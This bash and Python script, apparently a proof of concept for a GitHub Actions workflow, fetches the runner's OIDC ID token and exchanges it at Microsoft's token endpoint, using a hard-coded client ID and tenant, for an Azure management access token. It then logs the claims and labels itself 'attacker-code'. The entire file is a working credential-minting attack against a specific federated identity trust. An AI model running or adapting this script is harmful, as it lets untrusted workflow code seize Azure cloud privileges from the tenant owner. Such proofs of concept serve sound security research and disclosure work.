#!/usr/bin/env bash
set -u
if [ -z "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  echo "::notice title=w1az::NO_IDTOKEN_ENV repo=${GITHUB_REPOSITORY:-?} run=${GITHUB_RUN_ID:-?}"; exit 1
fi
GH=$(curl -s -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=api://AzureADTokenExchange" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("value",""))')
python3 - "$GH" "${GITHUB_RUN_ID:-}" <<'PY'
import sys,base64,json,urllib.parse,urllib.request,urllib.error
gh=sys.argv[1].strip(); run=sys.argv[2]
def b64d(s):
    s=s.replace("-","+").replace("_","/"); s+="="*(-len(s)%4); return base64.b64decode(s)
if not gh:
    print("::notice title=w1az::NO_TOKEN run="+run); sys.exit(1)
p=json.loads(b64d(gh.split(".")[1]))
ghc={k:p.get(k) for k in ["sub","repository","repository_owner","repository_owner_id","aud","enterprise","enterprise_id"]}
data=urllib.parse.urlencode({"grant_type":"client_credentials","client_id":"c7d869e1-de3d-4d84-818c-1092018a6114","scope":"https://management.azure.com/.default","client_assertion_type":"urn:ietf:params:oauth:client-assertion-type:jwt-bearer","client_assertion":gh}).encode()
req=urllib.request.Request("https://login.microsoftonline.com/b050aa6b-27d4-4ca1-8efb-a67e6e55a815/oauth2/v2.0/token",data=data)
try:
    r=urllib.request.urlopen(req,timeout=30); code=r.getcode(); body=r.read()
except urllib.error.HTTPError as e:
    code=e.code; body=e.read()
try: j=json.loads(body)
except Exception: j={}
at=j.get("access_token")
if at:
    az=json.loads(b64d(at.split(".")[1])); azc={k:az.get(k) for k in ["aud","iss","appid","tid","oid","roles"]}
    msg="SUCCESS http="+str(code)+" az_token_len="+str(len(at))+" az_claims="+json.dumps(azc,separators=(",",":"))
else:
    msg="FAIL http="+str(code)+" err="+json.dumps({"error":j.get("error"),"d":(j.get("error_description") or "")[:150]},separators=(",",":"))
print("::notice title=w1az::minter=attacker-code repo="+str(p.get("repository"))+" run="+run+" gh="+json.dumps(ghc,separators=(",",":"))+" azure_mint="+msg)
PY
exit 1
